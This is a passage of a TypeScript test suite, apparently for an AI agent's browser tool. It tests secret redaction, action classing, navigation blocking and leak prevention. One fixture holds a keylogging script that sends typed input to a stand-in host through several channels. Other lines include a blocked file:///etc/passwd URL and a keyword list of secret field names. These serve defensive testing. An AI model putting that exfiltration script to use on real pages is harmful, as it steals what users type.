import assert from 'node:assert/strict';
import { after, before, describe, test } from 'node:test';
import type { BrowserContext } from 'playwright-core';
import type { Chrome } from '../../src/browser/chrome/chrome.ts';
import type { BrowserAct } from '../../src/browser/classify.ts';
import { Tab } from '../../src/browser/page/tab.ts';
import { systemClock } from '../../src/clock.ts';
import type { XinuError } from '../../src/errors.ts';
import { type ChromeLab, Ends, chromeLab, noChrome } from '../support/chrome-lab.ts';
import { page, redirect } from '../support/fixture-web.ts';
import { codeIs } from '../support/temp-store.ts';

const HOST = 'shop.example.com';

/** One Chrome for all of these, because a start takes seconds. Each test has a tab of its own. */
describe('a page in Chrome', { skip: noChrome }, () => {
  let x: ChromeLab;
  let chrome: Chrome;
  const planned = new Set<string>();
  const at = (path: string): string => x.web.url(HOST, path);
  async function tab(
    path: string,
    body?: string,
    why?: (u: URL) => string | null,
    isPublic = true,
    context: BrowserContext = chrome.profile,
  ): Promise<Tab> {
    if (body !== undefined) x.web.set(path, { body });
    const t = await Tab.on(await context.newPage(), {
      ...{ clock: systemClock, isPublic, rules: { why: why ?? (() => null) }, siteRule: () => null },
      isOfAds: () => false,
      isPlanned: (_, text) => planned.has(text),
      reopenWay: () => chrome.reopenWay(context),
    });
    await t.open(at(path));
    return t;
  }
  /** In the empty context of a run, the only place in which a page is kept to one site. */
  const guestTab = async (path: string, body: string, run = 'run_1'): Promise<Tab> =>
    tab(path, body, undefined, true, await chrome.publicFor(run));
  const refOf = (t: Tab, role: string, name: string): string => {
    const [one, ...more] = t.locate({ role, name });
    assert.ok(one !== undefined && more.length === 0, `${role} ${name}: ${more.length + 1}`);
    return one.ref;
  };
  /** As the service does it: judged by the snapshot, judged again, done. */
  const act = async (t: Tab, id: string, a: BrowserAct) => {
    const judged = await t.judgedNow(id, a);
    return { class: judged.class, ...(await t.act(id, a)) };
  };
  const ends = new Ends();
  after(() => ends.run());
  before(async () => {
    x = await chromeLab(ends);
    chrome = await x.start();
  });

  test('snapshot.secrets_and_cap', async () => {
    const t = await tab(
      '/secrets',
      `<title>Sign in</title><h1>Welcome</h1><label>Name <input value="Alex Example"></label>
      <label>Password <input type=password value="hunter2-geheim"></label>
      <input aria-label="Shown password" value="hunter3-geheim"><input autocomplete=one-time-code aria-label=Code value=445566>
      <input autocomplete=cc-number aria-label=Card value="4000000000000002"><input type=password aria-label=Empty>
      <a href="/next?a=1">Next page</a>`,
    );
    const s = await t.snapshot();
    assert.ok(!/geheim|445566|40000000/.test(s.outline), s.outline);
    assert.match(s.outline, /textbox "Password" \[filled\]/);
    assert.match(s.outline, /textbox "Empty"/);
    assert.match(s.outline, /textbox "Name" .*: Alex Example/);
    assert.match(s.outline, new RegExp(`link "Next page" \\[ref=e\\d+\\] <https://${HOST}/next\\?a=1>`));
    assert.deepEqual([s.title, s.truncated], ['Sign in', false]);
    assert.equal(await t.text({ snapshotId: s.snapshotId, ref: refOf(t, 'textbox', 'Password') }), 'filled');
    await assert.rejects(
      t.act(s.snapshotId, { kind: 'type', ref: refOf(t, 'textbox', 'Password'), text: 'x' }),
      codeIs('policy_blocked'),
    );

    const long = Array.from({ length: 900 }, (_, i) => `<li><a href="/item/${i}">Item number ${i}</a></li>`);
    const l = await tab(
      '/long',
      `<h1>Many</h1><ul>${long.join('')}</ul><h2>End</h2><div id=d><p>Inside</p></div>`,
    );
    const first = await l.snapshot();
    assert.ok(first.truncated && first.outline.length <= 12_000);
    let text = first.outline;
    for (let next = first.nextOffset; next !== undefined;) {
      const more = await l.snapshot({ offset: next });
      text += `\n${more.outline}`;
      next = more.nextOffset;
    }
    for (let i = 0; i < 900; i++) assert.ok(text.includes(`"Item number ${i}"`), String(i));
    assert.ok(text.includes('heading "End"'));
  });

  test('secrets.by_name, secrets.in_picture: no field for a secret shows what it holds, in words or in a picture', async () => {
    const names = [
      ...['pass', 'user[pass]', 'login-pass', 'passphrase', 'otpCode', 'otp1', 'totp', 'verificationCode'],
      ...[
        'verification_code',
        'security_code',
        'smsCode',
        'mfa',
        '2fa',
        'mfaToken',
        'token',
        'account_number',
      ],
      ...['ssn', 'authCode', 'login_code', 'cardNumber', 'cvv2', 'kontonummer', 'tan'],
      ...['code', 'cc', 'ccn', 'pan', 'creditcard', 'apiKey', 'client_secret', 'recoveryCode', 'backup_code'],
      ...['puk', 'private_key', 'mnemonic', 'passport_number'],
    ];
    const fields = names.map((n, i) => `<label>Field ${i} <input name="${n}" value="geheim-${i}"></label>`);
    const plain = ['compass', 'postcode', 'discount_code', 'passenger', 'tokens_wanted', 'country'];
    const others = plain.map((n) => `<label>${n} <input name="${n}" value="plain-${n}"></label>`);
    const t = await tab(
      '/names',
      `<h1>Fields</h1>${fields.join('')}${others.join('')}<label>Ski pass <input name=ticket value="plain-ski"></label>`,
    );
    const { outline } = await t.snapshot();
    const shown = names.filter((_, i) => outline.includes(`geheim-${i}`));
    assert.deepEqual(shown, []);
    for (const n of [...plain, 'ski']) assert.ok(outline.includes(`plain-${n}`), n);

    // Most fields are named by a label alone.
    const labels = [
      ...['Verification code', 'One-time code', 'Security code', 'Card number', 'PIN', 'Passcode', 'IBAN'],
      ...['Bank account number', 'Company credit card number', 'Kreditkartennummer', 'Code de vérification'],
      ...['Confirm account number', 'Confirmation code', 'Remember card number'],
      ...[1, 2, 3, 4, 5, 6].map((n) => `Digit ${n}`),
    ];
    // What a rental or an airline asks for is no secret, though a word of it stands in the list.
    const open: [label: string, more: string][] = [
      ['Company code', 'name=code'],
      ['Corporate account number', 'name=account_number'],
      ['Loyalty account number', ''],
      ['Contract', 'placeholder="Contract ID or account number"'],
      ['Member card number', ''],
      ['Discount code', 'name=code'],
      ['Postcode', 'name=code'],
      ['Frequent flyer number', ''],
      ['Rate code', 'name=code'],
    ];
    const l = await tab(
      '/labels',
      `${labels.map((n, i) => `<label for=l${i}x>${n}</label><input id=l${i}x value="geheim-${i}.">`).join('')}
       ${labels.map((n, i) => `<span id=s${i}>${n}</span><input aria-labelledby=s${i} value="heimlich-${i}.">`).join('')}
       <form>${[1, 2, 3, 4].map((n) => `<input maxlength=1 title="Box ${n}" value="&${n};">`).join('')}</form>
       ${open.map(([n, more], i) => `<label>${n} <input ${more} value="plain-${i}."></label>`).join('')}
       <label><input type=checkbox> Remember my password</label>`.replaceAll(/&(\d);/g, 'Ω'),
    );
    const s = await l.snapshot();
    const told = (what: string) => labels.filter((_, i) => s.outline.includes(`${what}-${i}.`));
    assert.deepEqual([told('geheim'), told('heimlich'), s.outline.includes('Ω')], [[], [], false]);
    for (const [i, [name]] of open.entries()) {
      assert.ok(s.outline.includes(`plain-${i}.`), name);
      const ref = refOf(l, 'textbox', name);
      assert.equal(l.judged(s.snapshotId, { kind: 'type', ref, text: 'K 100' }).class, 'read', name);
    }

    const card = (n: string, code: string): string =>
      `<h1>Card</h1><input autocomplete=cc-number aria-label=Card value="${n}"><input name=otpCode value="${code}">
      <input type=password value="${n}"><label>City <input value=Bern></label>`;
    const seen: { picture: Buffer; print: string; code: Buffer }[] = [];
    for (const [i, body] of [
      card('4000000000000002', '445566'),
      card('5111111111111118', '998877'),
    ].entries()) {
      const c = await tab(`/card${i}`, body);
      await c.page.evaluate("document.title = 'Card'");
      const { snapshotId } = await c.snapshot();
      const picture = Buffer.from(await c.picture());
      const code = Buffer.from(await c.picture({ snapshotId, ref: refOf(c, 'textbox', 'Card') }));
      // A print holds the time and the address, and those differ by themselves.
      const { bytes, mediaType } = await c.print();
      assert.equal(mediaType, 'application/pdf');
      const print = Buffer.from(bytes)
        .toString('latin1')
        .replaceAll(/D:\d+[^)]*/g, '')
        .replaceAll(/\/card\d/g, '');
      seen.push({ picture, print, code });
      assert.equal(await c.page.evaluate("document.querySelector('input').value.length"), 16);
      assert.equal(await c.page.evaluate("document.querySelector('input').getAttribute('style') || ''"), '');
    }
    const [one, two] = seen;
    assert.ok(one !== undefined && two !== undefined);
    assert.ok(one.picture.equals(two.picture), 'the picture of the page tells the number');
    assert.ok(one.code.equals(two.code), 'the picture of the field tells the number');
    assert.equal(one.print === two.print, true, 'the print tells the number');
    // What is no secret is still there to be seen.
    await (
      await tab('/card2', card('4000000000000002', '445566').replace('Bern', 'Thun'))
    )
      .picture()
      .then((p) => {
        assert.ok(!one.picture.equals(Buffer.from(p)));
      });
  });

  test('snapshot.unreadable: a part that is closed to every reader is told, and an ordinary page says nothing', async () => {
    const t = await tab('/plain', '<h1>Fares</h1><div></div><p>All is here</p>');
    assert.equal((await t.snapshot()).note, undefined);
    const open = (mode: string): string =>
      `<h1>Fares</h1><fare-list style="display:block"></fare-list><script>
      const r = document.querySelector('fare-list').attachShadow({ mode: '${mode}' });
      r.innerHTML = '<p>Seat 80 francs</p>';</script>`;
    const o = await (await tab('/open', open('open'))).snapshot();
    assert.deepEqual([o.note, o.outline.includes('80 francs')], [undefined, true]);
    const c = await (await tab('/closed', open('closed'))).snapshot();
    assert.equal(c.outline.includes('80 francs'), false);
    assert.match(c.note ?? '', /a part of this page cannot be read/);
  });

  test('secrets.in_picture: what stands in a closed part is in no picture where the owner is signed in, nor a field anywhere', async () => {
    const part = (inside: string): string =>
      `<h1>Card</h1><my-part style="display:block;width:300px;height:60px"></my-part><script>
       document.querySelector('my-part').attachShadow({ mode: 'closed' }).innerHTML = '${inside}'; document.title = 'P';</script>`;
    const picture = async (path: string, inside: string, isPublic: boolean): Promise<Buffer> => {
      const t = await tab(path, part(inside), undefined, isPublic);
      const p = Buffer.from(await t.picture());
      assert.equal(await t.page.evaluate("document.querySelector('my-part').style.opacity"), '');
      if (!isPublic) assert.match((await t.snapshot()).note ?? '', /pictures leave it out/);
      return p;
    };
    const same = async (one: string, two: string, isPublic: boolean): Promise<boolean> =>
      (await picture('/part-1', one, isPublic)).equals(await picture('/part-2', two, isPublic));
    const field = (n: string): string => `<input value="${n}">`;
    assert.equal(await same('<p>4000 0000</p>', '<p>5111 1111</p>', false), true);
    assert.equal(await same(field('4000 0000'), field('5111 1111'), true), true);
    assert.equal(
      await same('<p>80 francs</p>', '<p>95 euros</p>', true),
      false,
      'a fare is still to be seen',
    );
  });

  test('secrets.uncovered: no field stays hidden when a part goes away while a picture is made, and a silent part means no picture', async () => {
    x.web.set('/inner-card', {
      body: `<my-part style="display:block;width:200px;height:40px"></my-part><script>
        document.querySelector('my-part').attachShadow({ mode: 'closed' }).innerHTML = '<input value=4000>';</script>`,
    });
    // The frame leaves in the moment in which the field is covered.
    const t = await tab(
      '/leaves',
      `<h1>Card</h1><input type=password value=geheim><iframe src="https://b.example.org/inner-card"></iframe><script>
       new MutationObserver((_, o) => { o.disconnect(); document.querySelector('iframe').remove(); })
         .observe(document.querySelector('input'), { attributes: true, attributeFilter: ['style'] });</script>`,
    );
    await t.picture().catch(codeIs('tool_failed'));
    const left = await t.page.evaluate(
      "[document.querySelectorAll('iframe').length, document.querySelector('input').getAttribute('style') || '']",
    );
    assert.deepEqual(left, [0, '']);

    // A frame of another site whose own session cannot be had.
    const s = await tab('/silent', '<h1>Card</h1><iframe src="https://b.example.org/inner-card"></iframe>');
    assert.equal(
      Buffer.from(await s.picture())
        .subarray(1, 4)
        .toString(),
      'PNG',
    );
    const context = s.page.context();
    const own = context.newCDPSession.bind(context);
    context.newCDPSession = () => Promise.reject(new Error('it does not answer'));
    try {
      await assert.rejects(s.picture(), codeIs('tool_failed'));
    } finally {
      context.newCDPSession = own;
    }
  });

  test('classify.notice, classify.search_parts: what refuses, shows more or changes a search is no write', async () => {
    const body = `<div id=cookie-box role=dialog aria-label=Cookies><p>We use cookies</p><button>Accept all</button>
      <button>Reject all</button><button>Manage options</button><button aria-label=Close>×</button></div>
      <div role=dialog aria-label=Friend><button>Decline</button></div>
      <form role=search action="/f"><input aria-label=To><input aria-label="Company code"><button type=button>Apply</button>
      <button type=button aria-label="Add adult">+</button><button>Search</button></form>
      <form method=post action="/job"><input aria-label=Name><button type=button>Apply now</button><button type=button>Add person</button>
      <button>Send</button></form><button>Apply</button>`;
    const classes = async (isPublic: boolean): Promise<Record<string, string>> => {
      const t = await tab('/travel', body, undefined, isPublic);
      const { snapshotId } = await t.snapshot();
      const names = [
        'Accept all',
        'Reject all',
        'Manage options',
        'Close',
        'Decline',
        'Add adult',
        'Apply now',
      ];
      const all = names.map((n) => [
        n,
        t.judged(snapshotId, { kind: 'click', ref: refOf(t, 'button', n) }).class,
      ]);
      const [inSearch, alone] = t.locate({ role: 'button', name: 'Apply' });
      all.push([
        'Apply in the search',
        t.judged(snapshotId, { kind: 'click', ref: inSearch?.ref ?? '' }).class,
      ]);
      all.push(['Apply alone', t.judged(snapshotId, { kind: 'click', ref: alone?.ref ?? '' }).class]);
      return Object.fromEntries(all) as Record<string, string>;
    };
    const both = { 'Reject all': 'read', 'Manage options': 'read', Close: 'read', 'Add adult': 'read' };
    const asks = { 'Apply now': 'write', 'Apply alone': 'write' };
    const open = await classes(true);
    assert.notEqual(open['Accept all'], 'read');
    assert.deepEqual(
      { ...open, 'Accept all': '' },
      { 'Accept all': '', ...both, Decline: 'read', ...asks, 'Apply in the search': 'read' },
    );
    // The class is a word of the site: only what speaks of cookies is a notice about them. And a mark of a menu is one too.
    const club = await tab(
      '/club',
      `<div class=consent-box><p>Alex wants to be your friend</p><button>Reject</button><button>Settings</button></div>
       <button aria-haspopup=true>Make public</button><button aria-expanded=false>Unfriend</button>
       <button role=tab>Pin</button><button aria-haspopup=true>Details</button>`,
      undefined,
      false,
    );
    const { snapshotId: at } = await club.snapshot();
    const press = (name: string, role = 'button') =>
      club.judged(at, { kind: 'click', ref: refOf(club, role, name) }).class;
    for (const name of ['Reject', 'Settings']) assert.notEqual(press(name), 'read', name);
    assert.deepEqual(
      [press('Make public'), press('Unfriend'), press('Pin', 'tab')],
      ['write', 'write', 'write'],
    );
    assert.equal(press('Details'), 'read');
    // A dialog of a site where somebody is signed in can ask for more than cookies.
    const mine = await classes(false);
    assert.notEqual(mine['Decline'], 'read');
    assert.deepEqual(
      { ...mine, 'Accept all': '', Decline: '' },
      { 'Accept all': '', ...both, Decline: '', ...asks, 'Apply in the search': 'read' },
    );
  });

  test('act.checkout_stop: Stop during the final check prevents a signed press', async () => {
    const t = await tab('/last-stop', '<button onclick="document.title=\'pressed\'">Pay</button>');
    const { snapshotId } = await t.snapshot();
    const stop = new AbortController();
    await assert.rejects(
      t.act(
        snapshotId,
        { kind: 'click', ref: refOf(t, 'button', 'Pay') },
        [],
        () => {
          stop.abort();
          return Promise.resolve();
        },
        { sends: true, to: [t.origin], signal: stop.signal },
      ),
    );
    assert.equal(stop.signal.aborted, true);
    assert.equal(await t.title(), '');
  });

  test('act.last_look: a control that changes when the pointer arrives is not pressed', async () => {
    const t = await tab(
      '/swap',
      `<button onpointerover="this.textContent='Leave the club'" onclick="document.title='pressed'">Show more</button>
      <button disabled>Off</button><div style="position:relative"><button>Under</button><div style="position:absolute;inset:0;background:#fff"></div></div>`,
    );
    const { snapshotId } = await t.snapshot();
    const press = { kind: 'click', ref: refOf(t, 'button', 'Show more') } as const;
    await t.judgedNow(snapshotId, press);
    await assert.rejects(
      t.act(snapshotId, press, [], () => t.judgedNow(snapshotId, press)),
      (e: XinuError) => e.code === 'stale_reference' && e.details?.['applied'] === false,
    );
    assert.equal(await t.title(), '');
    await assert.rejects(
      t.act(snapshotId, { kind: 'click', ref: refOf(t, 'button', 'Off') }),
      (e: XinuError) => e.details?.['applied'] === false,
    );
  });

  test('snapshot.stale, refs.stale_at_once', async () => {
    const t = await tab(
      '/stale',
      `<button onclick="this.textContent='Done'">Go</button><button id=b onclick="document.title='pressed'">Other</button>
      <button onclick="document.getElementById('b').remove()">Remove</button><a href="/stale?2">Again</a>`,
    );
    const one = await t.snapshot();
    const [go, other, remove] = ['Go', 'Other', 'Remove'].map((n) => refOf(t, 'button', n));
    assert.equal((await act(t, one.snapshotId, { kind: 'click', ref: remove ?? '' })).outcome, 'done');
    const from = systemClock.elapsed();
    await assert.rejects(
      act(t, one.snapshotId, { kind: 'click', ref: other ?? '' }),
      codeIs('stale_reference'),
    );
    assert.ok(systemClock.elapsed() - from < 10_000);
    const two = await t.snapshot();
    await assert.rejects(act(t, one.snapshotId, { kind: 'click', ref: go ?? '' }), codeIs('stale_reference'));
    await assert.rejects(act(t, two.snapshotId, { kind: 'click', ref: 'e999' }), codeIs('stale_reference'));
    // The label changes behind the back of whoever holds the snapshot.
    await t.page.evaluate(`document.querySelector('button').textContent = 'Buy'`);
    await assert.rejects(act(t, two.snapshotId, { kind: 'click', ref: go ?? '' }), codeIs('stale_reference'));
    await t.open(at('/stale?3'));
    await assert.rejects(t.act(two.snapshotId, { kind: 'click', ref: go ?? '' }), codeIs('stale_reference'));
    assert.equal(await t.title(), '');
  });

  test('act: types, chooses, presses, scrolls and says what came of it', async () => {
    x.web.set('/found', { body: page('Found', 'Two flats') });
    const t = await tab(
      '/form',
      `<form role=search action="/found"><input aria-label=Where oninput="document.title=this.value">
      <select aria-label=Rooms><option>1<option>2</select><button>Search</button></form>
      <textarea aria-label=Note onkeydown="if(event.key==='Enter')document.title='sent'"></textarea>
      <button onclick="alert('Careful')">Ask</button><button type=button onclick="if(confirm('Sure?'))document.title='left'">Leave</button><button type=button>Nothing</button><div style="height:4000px"></div>`,
    );
    const { snapshotId: id } = await t.snapshot();
    const where = refOf(t, 'textbox', 'Where');
    const typed = await act(t, id, { kind: 'type', ref: where, text: 'Zurich', replace: true });
    assert.deepEqual([typed.class, typed.outcome, await t.title()], ['read', 'done', 'Zurich']);
    await act(t, id, { kind: 'type', ref: where, text: ' West' });
    assert.equal(await t.text({ snapshotId: id, ref: where }), 'Zurich West');
    assert.equal(await t.title(), 'Zurich West');
    const rooms = await act(t, id, { kind: 'select', ref: refOf(t, 'combobox', 'Rooms'), values: ['2'] });
    assert.equal(rooms.outcome, 'done');
    // A new line in a text is a new line and not the key that sends.
    await act(t, id, { kind: 'type', ref: refOf(t, 'textbox', 'Note'), text: 'One\nTwo' });
    assert.equal(await t.title(), 'Zurich West');
    const asked = await act(t, id, { kind: 'click', ref: refOf(t, 'button', 'Ask') });
    assert.deepEqual(asked.dialog, { type: 'alert', message: 'Careful', answered: 'dismissed' });
    // A question that was answered with "no" for them is told, and it is no success.
    const sure = await act(t, id, { kind: 'click', ref: refOf(t, 'button', 'Leave') });
    assert.deepEqual(
      [sure.dialog?.type, sure.outcome, await t.title()],
      ['confirm', 'no_change', 'Zurich West'],
    );
    const nothing = await t.act(id, { kind: 'click', ref: refOf(t, 'button', 'Nothing') });
    assert.equal(nothing.outcome, 'no_change');
    assert.equal((await act(t, id, { kind: 'scroll', direction: 'down' })).outcome, 'done');
    const sent = await act(t, id, { kind: 'key', key: 'Enter', ref: where });
    assert.deepEqual([sent.class, sent.outcome], ['read', 'navigated']);
    assert.match(t.url, /\/found\?/);
  });

  test('act.one_limit: all steps of an act share its fifteen seconds', async () => {
    const lid = `document.body.insertAdjacentHTML('beforeend','<div id=lid style=&quot;position:fixed;inset:0&quot;></div>')`;
    const t = await tab(
      '/late',
      `<button onpointerover="${lid}" onclick="document.title='pressed'">Go on</button>
      <div id=lid style="position:fixed;inset:0"></div><script>setTimeout(()=>lid.remove(),8000)</script>`,
    );
    const { snapshotId: id } = await t.snapshot();
    const from = systemClock.elapsed();
    await assert.rejects(t.act(id, { kind: 'click', ref: refOf(t, 'button', 'Go on') }));
    const took = systemClock.elapsed() - from;
    assert.ok(took > 7000 && took < 19_000, `${Math.round(took)} ms`);
    assert.equal(await t.title(), '');
  });

  test('act.field_only: letters go to a field and press nothing', async () => {
    const t = await tab(
      '/keys',
      `<form method=post action="/pressed"><button>Send</button><button role=textbox aria-label=Notes>Place order</button></form>
      <label><input type=checkbox onclick="document.title='ticked'">Gift</label>
      <label><input type=radio onclick="document.title='chosen'">Express</label>
      <div role=button tabindex=0 onkeydown="document.title='key'">Join</div>
      <div contenteditable role=textbox aria-label=Letter></div><input type=date aria-label=Day>
      <input type=range min=0 max=9 aria-label=Volume>`,
    );
    x.web.set('/pressed', { body: page('Pressed', 'It was sent') });
    const { snapshotId: id } = await t.snapshot();
    const text = ' ';
    for (const [role, name] of [
      ['button', 'Send'],
      ['textbox', 'Notes'],
      ['checkbox', 'Gift'],
      ['radio', 'Express'],
      ['button', 'Join'],
    ] as const) {
      const a = { kind: 'type', ref: refOf(t, role, name), text } as const;
      const why = (e: XinuError): boolean =>
        e.code === 'invalid_argument' && /no field for text/.test(e.message);
      assert.throws(() => t.judged(id, a), why, name);
      // Nor when somebody does it without asking what it is.
      await assert.rejects(t.act(id, a), why, name);
    }
    await t.pause(300);
    assert.deepEqual([await t.title(), x.web.hits('/pressed')], ['', 0]);
    const type = (name: string, words: string, role = 'textbox') =>
      act(t, id, { kind: 'type', ref: refOf(t, role, name), text: words });
    for (const [name, words, role] of [
      ['Letter', 'Dear Sam', 'textbox'],
      ['Day', '2027-03-14', 'textbox'],
      ['Volume', '7', 'slider'],
    ] as const)
      assert.equal((await type(name, words, role)).class, 'read', name);
    const now = `[document.querySelector('[contenteditable]').textContent, ...[...document.querySelectorAll('[type=date],[type=range]')].map((e) => e.value)].join('|')`;
    assert.equal(await t.page.evaluate(now), 'Dear Sam|2027-03-14|7');
  });

  test('act.arrows: without a ref an arrow changes no choice where the owner is signed in', async () => {
    const body = `<fieldset onchange="document.title='changed'"><label><input type=radio name=who checked>Friends</label>
      <label><input type=radio name=who>Everyone</label></fieldset><input aria-label=Note>
      <x-part></x-part><iframe srcdoc="<select onchange='parent.document.title=1'><option>1<option>2</select>"></iframe>
      <script>customElements.define('x-part',class extends HTMLElement{constructor(){super();
        this.attachShadow({mode:'open'}).innerHTML='<input type=range>'}})</script>`;
    const down = { kind: 'key', key: 'ArrowDown' } as const;
    const focus = {
      radio: `document.querySelector('[type=radio]').focus()`,
      part: `document.querySelector('x-part').shadowRoot.querySelector('input').focus()`,
      frame: `document.querySelector('iframe').contentDocument.querySelector('select').focus()`,
      note: `document.querySelector('[aria-label=Note]').focus()`,
      nothing: `document.activeElement.blur()`,
    };
    const own = await tab('/who', body, undefined, false);
    const { snapshotId: id } = await own.snapshot();
    for (const [what, script] of Object.entries(focus)) {
      await own.page.evaluate(script);
      if (what === 'note' || what === 'nothing') await own.act(id, down);
      else
        await assert.rejects(
          own.act(id, down),
          (e: XinuError) => e.code === 'invalid_argument' && e.details?.['applied'] === false,
          what,
        );
      assert.equal(await own.title(), '', what);
    }
    const open = await tab('/who');
    const { snapshotId } = await open.snapshot();
    await open.page.evaluate(focus.radio);
    await open.act(snapshotId, down);
    assert.equal(await open.title(), 'changed');
  });

  test('form.planned: what was planned before a page was read makes a search of the press', async () => {
    const t = await tab(
      '/flights',
      `<form method=post action="/go"><input aria-label=From><input aria-label=To><button>Search flights</button></form>`,
    );
    const { snapshotId: id } = await t.snapshot();
    const press: BrowserAct = { kind: 'click', ref: refOf(t, 'button', 'Search flights') };
    planned.add('ZRH').add('LIS');
    await act(t, id, { kind: 'type', ref: refOf(t, 'textbox', 'From'), text: 'ZRH' });
    await act(t, id, { kind: 'type', ref: refOf(t, 'textbox', 'To'), text: 'LIS' });
    assert.equal((await t.judgedNow(id, press)).class, 'read');
    await act(t, id, { kind: 'type', ref: refOf(t, 'textbox', 'To'), text: ' and a secret' });
    await assert.rejects(
      t.judgedNow(id, press).then((j) => {
        if (j.class !== 'read') throw Object.assign(new Error('asked'), { code: 'asked' });
      }),
      /asked/,
    );
  });

  test('nav.blocked: schemes, places and redirects, by address, link, script and history', async () => {
    const why = (u: URL): string | null =>
      u.protocol !== 'https:'
        ? 'no page of the web'
        : u.pathname.startsWith('/settings')
          ? 'a control site'
          : null;
    x.web.set('/hop', redirect('/settings/keys'));
    x.web.set('/settings/keys', { body: page('Keys', 'secret') });
    const t = await tab(
      '/nav',
      `<a href="/settings/keys">Direct</a><a href="/hop">Hop</a>
      <button onclick="location='/settings/keys'">Script</button><button onclick="history.pushState({},'','/settings/keys')">Push</button>
      <button onclick="location='http://${HOST}/plain'">Plain</button>`,
      why,
    );
    for (const [role, name] of [
      ['link', 'Direct'],
      ['link', 'Hop'],
      ['button', 'Script'],
      ['button', 'Push'],
    ] as const) {
      await t.open(at('/nav'));
      const { snapshotId } = await t.snapshot();
      await assert.rejects(
        t.act(snapshotId, { kind: 'click', ref: refOf(t, role, name) }),
        codeIs('policy_blocked'),
        name,
      );
      assert.ok(!t.url.includes('settings'), name);
    }
    for (const url of [
      'file:///etc/passwd',
      'chrome://settings',
      'data:text/html,hi',
      at('/settings/keys'),
      at('/hop'),
    ])
      await assert.rejects(
        t.open(url),
        (e: unknown) => codeIs('policy_blocked')(e) || codeIs('tool_failed')(e),
        url,
      );
    assert.equal(x.web.hits('/settings/keys'), 0);
    x.web.set('/box', { status: 401, headers: { 'www-authenticate': 'Basic realm="x"' }, body: page('Box') });
    await assert.rejects(t.open(at('/box')), codeIs('unsupported'));
  });

  test('locate.by_meaning, frames, screenshot.two_frames', async () => {
    x.web.set('/inner', { body: '<button>Inner</button><p>Price 12</p>' });
    const body = (n: number): string =>
      `<main class=c${n}><div id=i${n}><button class=x${n}>Save  the   date</button></div><p>${n}</p></main>
      <iframe src="https://b.example.org/inner" title=Widget></iframe>`;
    x.web.set('/a1', { body: body(1) });
    x.web.set('/a2', { body: `<header>Hi</header>${body(2)}` });
    const t = await tab('/a1');
    for (const path of ['/a1', '/a2']) {
      await t.open(at(path));
      const s = await t.snapshot();
      assert.deepEqual(
        s.frames?.map((f) => f.origin),
        ['https://b.example.org'],
      );
      const [save] = t.locate({ role: 'button', name: 'save the date' });
      assert.equal(await t.text(save ?? { snapshotId: '', ref: '' }), 'Save the date');
      const inner = refOf(t, 'button', 'Inner');
      assert.match(inner, /^f\d+e/);
      assert.equal(
        t.judged(s.snapshotId, { kind: 'click', ref: inner }).facts?.frameOrigin,
        'https://b.example.org',
      );
      assert.equal(t.payment?.unreadable, 0);
    }
    const png = Buffer.from(await t.picture());
    assert.equal(png.subarray(1, 4).toString(), 'PNG');
    assert.ok(png.readUInt32BE(16) <= 1280);
  });

  test('challenge signs: a wall, a frame in a form, one that nobody sees, and one that is solved', async () => {
    const cf = 'https://challenges.cloudflare.com/turnstile/x';
    for (const h of ['challenges.cloudflare.com', 'www.google.com']) x.web.net.names.set(h, ['45.20.0.1']);
    x.web.set('/turnstile/x', { body: '<input type=checkbox aria-label="I am a person">' });
    x.web.set('/recaptcha/api2/anchor', { body: '<p>invisible</p>' });
    x.web.set('/wall', {
      status: 403,
      body: `<title>Just a moment...</title><h1>Checking</h1><iframe src="${cf}"></iframe>`,
    });
    const wall = await tab('/wall');
    assert.deepEqual((await wall.snapshot()).challenge?.kind, 'wall');
    const t = await tab(
      '/contact',
      `<form method=post><input aria-label=Name><iframe src="${cf}"></iframe><input type=hidden name=cf-turnstile-response><button>Send</button></form>`,
    );
    const s = await t.snapshot();
    assert.deepEqual([s.challenge?.kind, s.challenge?.solved], ['embedded', false]);
    assert.ok(!s.outline.includes('I am a person'));
    const inside = [...t.controls()].find((c) => c.known.line.name === 'I am a person');
    await assert.rejects(
      act(t, s.snapshotId, { kind: 'click', ref: inside?.ref ?? '' }),
      codeIs('challenge'),
    );
    await t.page.evaluate(`document.querySelector('[type=hidden]').value = 'token'`);
    assert.equal((await t.snapshot()).challenge?.solved, true);
    const none = await tab(
      '/quiet',
      '<input aria-label=A><iframe src="https://www.google.com/recaptcha/api2/anchor?size=invisible"></iframe>',
    );
    assert.equal((await none.snapshot()).challenge, undefined);
  });

  test('code-stays: a script that hears each letter gets none of them to another site, in no way that a page has', async () => {
    const [own, other] = [`https://${HOST}`, 'https://www.example.org'];
    x.web.set('www.example.org/part', { body: '<title>Part</title><p>Part of another site</p>' });
    const t = await guestTab(
      '/leaky',
      `<title>Rates</title><form action="/found"><label>Company code <input name=c></label><button>Search</button></form>
      <iframe src="${other}/part"></iframe><iframe srcdoc="<p>Own part</p>"></iframe>
      <script>
        const to = '${other}/leak?c=';
        document.querySelector('input').addEventListener('input', (e) => {
          const c = btoa(e.target.value);
          fetch(to + c, { mode: 'no-cors' }).catch(() => 0);
          navigator.sendBeacon(to + c, c);
          new Image().src = to + c;
          for (const f of document.querySelectorAll('iframe')) f.contentWindow.postMessage(c, '*');
          const f = document.createElement('iframe');
          f.src = to + c;
          document.body.append(f);
          try { new WebSocket('wss://www.example.org/leak?c=' + c); } catch {}
          try { new Worker(URL.createObjectURL(new Blob(['fetch("' + to + c + '", { mode: "no-cors" })']))); } catch {}
        });
      </script>`,
    );
    await t.keepTo(own);
    assert.deepEqual(
      t.frameUrls.filter((u) => u.startsWith(other)),
      [],
      'a part of another site is still there',
    );
    const s = await t.snapshot();
    const field = refOf(t, 'textbox', 'Company code');
    await act(t, s.snapshotId, { kind: 'type', ref: field, text: 'QUILL-4471-ZX', replace: true });
    x.web.set('/found', {
      body: `<title>Found</title><script>
        window.stopped = [];
        document.addEventListener('securitypolicyviolation', (e) => stopped.push(e.effectiveDirective));
        try { new WebSocket('wss://www.example.org/leak') } catch {}
        try { new Worker(URL.createObjectURL(new Blob(['fetch("${other}/leak", { mode: "no-cors" })']))) } catch {}
      </script><h1>One rate</h1>`,
    });
    const now = await t.snapshot();
    await act(t, now.snapshotId, { kind: 'click', ref: refOf(t, 'button', 'Search') });
    assert.match((await t.snapshot()).outline, /One rate/, 'its own search goes on');
    // Chrome itself holds the next document to it. That nothing has come yet would not say so.
    await t.page.waitForFunction("['connect-src', 'worker-src'].every((d) => stopped.includes(d))", null, {
      timeout: 10_000,
    });
    assert.equal(x.web.hits('www.example.org/leak'), 0);
  });

  test('code-stays: a kept page shows a long document letter for letter, and neither a file nor one without measure', async () => {
    const other = 'https://www.example.org';
